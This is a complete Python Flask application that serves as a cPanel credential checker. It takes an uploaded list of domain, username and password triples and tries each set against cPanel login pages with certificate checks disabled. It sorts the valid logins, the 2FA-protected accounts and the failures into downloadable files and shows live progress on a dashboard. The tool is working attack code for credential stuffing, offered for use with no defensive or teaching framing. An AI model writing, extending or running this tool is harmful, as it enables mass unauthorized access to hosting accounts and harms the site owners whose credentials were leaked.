import os
import sys
import random
import requests
import urllib3
import threading
import time
import json
from datetime import datetime
from queue import Queue, Empty
from flask import Flask, render_template, request, jsonify, Response

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

app = Flask(__name__)
app.config['MAX_CONTENT_LENGTH'] = 16 * 1024 * 1024  # 16MB max upload

UPLOAD_FOLDER = os.path.join(os.path.dirname(__file__), 'uploads')
RES_FOLDER = os.path.join(os.path.dirname(__file__), 'Res_Lab')
os.makedirs(UPLOAD_FOLDER, exist_ok=True)
os.makedirs(RES_FOLDER, exist_ok=True)

# Global state
scanner_state = {
    'running': False,
    'thread': None,
    'stop_flag': False,
    'queue': Queue(),
    'stats': {
        'total': 0,
        'processed': 0,
        'success': 0,
        'twofa': 0,
        'failed': 0,
        'remaining': 0
    },
    'results': []  # In-memory results for current session
}

User_device = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0'
}


def masked_random(value, visible_chars=2):
    if not value or len(value) <= visible_chars:
        return value
    masked = ["*"] * len(value)
    indices = random.sample(range(len(value)), visible_chars)
    for i in indices:
        masked[i] = value[i]
    return "".join(masked)


def funct_masked_domain(url):
    if "://" in url:
        scheme, rest = url.split("://", 1)
    else:
        scheme, rest = "", url
    if "/" in rest:
        domain, path = rest.split("/", 1)
    else:
        domain, path = rest, ""
    domain_parts = domain.split(".")
    if len(domain_parts) > 2:
        subdomains = ".".join(domain_parts[:-2])
        base_domain = domain_parts[-2]
        tld = domain_parts[-1]
        subdomains = masked_random(subdomains)
        masked_base = masked_random(base_domain)
        masked_domain = f"{subdomains}.{masked_base}.{tld}"
    elif len(domain_parts) == 2:
        base_domain, tld = domain_parts
        masked_base = masked_random(base_domain)
        masked_domain = f"{masked_base}.{tld}"
    else:
        return "/****"
    masked_url = f"{scheme}://{masked_domain}"
    if path:
        masked_url += f"/{path}"
    return masked_url


def save_log(err):
    try:
        with open(os.path.join(RES_FOLDER, 'Error_Logs.txt'), 'a', encoding='utf-8') as f:
            f.write(f"[{datetime.now()}] {str(err)}\n")
    except:
        pass


def cpanel_login(cp_domain, cp_user, cp_pass):
    data_log = {'user': cp_user, 'pass': cp_pass}
    if ':2083' in cp_domain:
        dom_part = str(cp_domain).split(':2083')
        cp_url = dom_part[0] + ':2083/login'
    elif ':2082' in cp_domain:
        dom_part = str(cp_domain).split(':2082')
        cp_url = dom_part[0] + ':2082/login'
    else:
        cp_url = cp_domain
        if not cp_url.endswith('/login'):
            cp_url = cp_url.rstrip('/') + '/login'

    try:
        cp_res = requests.post(
            cp_url,
            data=data_log,
            headers=User_device,
            verify=False,
            timeout=10
        )
        if 'tfa_login_form' in cp_res.text:
            return "2FA"
        keyword_success = [
            'lblDomainName',
            'MASTER.securityToken',
            'item_file_manager',
            '"status":1,',
            'Last Login IP Address',
            'Shared IP Address'
        ]
        for kw in keyword_success:
            if kw in cp_res.text:
                return True
        return False
    except Exception as e:
        save_log(e)
        return False


def emit_event(event_type, data):
    scanner_state['queue'].put({'type': event_type, 'data': data})


def scanner_worker(file_path):
    scanner_state['running'] = True
    scanner_state['stop_flag'] = False
    scanner_state['results'] = []
    scanner_state['stats'] = {
        'total': 0,
        'processed': 0,
        'success': 0,
        'twofa': 0,
        'failed': 0,
        'remaining': 0
    }

    # Clear previous result files
    for fname in ['CP_Success.txt', 'CP_2FA.txt', 'CP_Trash.txt']:
        fpath = os.path.join(RES_FOLDER, fname)
        if os.path.exists(fpath):
            os.remove(fpath)

    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = [line.strip() for line in f.read().splitlines() if line.strip()]
    except Exception as e:
        emit_event('error', {'message': str(e)})
        scanner_state['running'] = False
        return

    total = len(lines)
    scanner_state['stats']['total'] = total
    emit_event('total', {'total': total})

    for idx, cp_format in enumerate(lines):
        if scanner_state['stop_flag']:
            emit_event('stopped', {'message': 'Scan stopped by user'})
            break

        parts = cp_format.split('|')
        if len(parts) < 3:
            continue

        domain = parts[0]
        user = parts[1]
        password = parts[2]

        if '/login' in domain:
            domain = domain.split('/login')[0]

        scanner_state['stats']['processed'] = idx + 1
        scanner_state['stats']['remaining'] = total - (idx + 1)
        emit_event('progress', {
            'processed': idx + 1,
            'remaining': total - (idx + 1),
            'current': domain
        })

        result = cpanel_login(domain, user, password)

        entry = {
            'domain': domain,
            'user': user,
            'password': password,
            'masked_domain': funct_masked_domain(domain),
            'masked_user': masked_random(user),
            'masked_password': masked_random(password),
            'status': 'failed'
        }

        if result == "2FA":
            scanner_state['stats']['twofa'] += 1
            entry['status'] = '2fa'
            emit_event('2fa', {'count': scanner_state['stats']['twofa']})
            with open(os.path.join(RES_FOLDER, 'CP_2FA.txt'), 'a', encoding='utf-8') as f:
                f.write(f'{domain}|{user}|{password}\n')
        elif result is True:
            scanner_state['stats']['success'] += 1
            entry['status'] = 'success'
            emit_event('success', {
                'count': scanner_state['stats']['success'],
                'entry': entry
            })
            with open(os.path.join(RES_FOLDER, 'CP_Success.txt'), 'a', encoding='utf-8') as f:
                f.write(f'{domain}|{user}|{password}\n')
        else:
            scanner_state['stats']['failed'] += 1
            entry['status'] = 'failed'
            emit_event('failed', {'count': scanner_state['stats']['failed']})
            with open(os.path.join(RES_FOLDER, 'CP_Trash.txt'), 'a', encoding='utf-8') as f:
                f.write(f'{domain}|{user}|{password}\n')

        scanner_state['results'].append(entry)
        time.sleep(0.1)  # Small delay to prevent overwhelming

    emit_event('finished', scanner_state['stats'])
    scanner_state['running'] = False


@app.route('/')
def index():
    return render_template('index.html')


@app.route('/upload', methods=['POST'])
def upload():
    if 'file' not in request.files:
        return jsonify({'error': 'No file provided'}), 400
    file = request.files['file']
    if file.filename == '':
        return jsonify({'error': 'Empty filename'}), 400

    filepath = os.path.join(UPLOAD_FOLDER, 'current_list.txt')
    file.save(filepath)
    return jsonify({'message': 'File uploaded', 'filename': file.filename})


@app.route('/start', methods=['POST'])
def start_scan():
    if scanner_state['running']:
        return jsonify({'error': 'Already running'}), 400

    filepath = os.path.join(UPLOAD_FOLDER, 'current_list.txt')
    if not os.path.exists(filepath):
        return jsonify({'error': 'No file uploaded. Please upload first.'}), 400

    scanner_state['stop_flag'] = False
    t = threading.Thread(target=scanner_worker, args=(filepath,))
    t.daemon = True
    t.start()
    scanner_state['thread'] = t
    return jsonify({'message': 'Scan started'})


@app.route('/stop', methods=['POST'])
def stop_scan():
    scanner_state['stop_flag'] = True
    return jsonify({'message': 'Stop signal sent'})


@app.route('/stream')
def stream():
    def event_stream():
        while True:
            try:
                msg = scanner_state['queue'].get(timeout=1)
                yield f"data: {json.dumps(msg)}\n\n"
            except Empty:
                if not scanner_state['running'] and scanner_state['queue'].empty():
                    yield f"data: {json.dumps({'type': 'heartbeat'})}\n\n"
                continue
            except GeneratorExit:
                break
    return Response(event_stream(), mimetype='text/event-stream')


@app.route('/download/<result_type>')
def download(result_type):
    filename = {
        'success': 'CP_Success.txt',
        '2fa': 'CP_2FA.txt',
        'trash': 'CP_Trash.txt'
    }.get(result_type)
    if not filename:
        return jsonify({'error': 'Invalid type'}), 400

    filepath = os.path.join(RES_FOLDER, filename)
    if not os.path.exists(filepath):
        return jsonify({'error': 'File not found'}), 404

    def generate():
        with open(filepath, 'r', encoding='utf-8') as f:
            yield from f

    return Response(generate(), mimetype='text/plain', headers={
        'Content-Disposition': f'attachment; filename={filename}'
    })


@app.route('/results')
def get_results():
    return jsonify({
        'results': scanner_state['results'],
        'stats': scanner_state['stats']
    })


if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True, threaded=True)
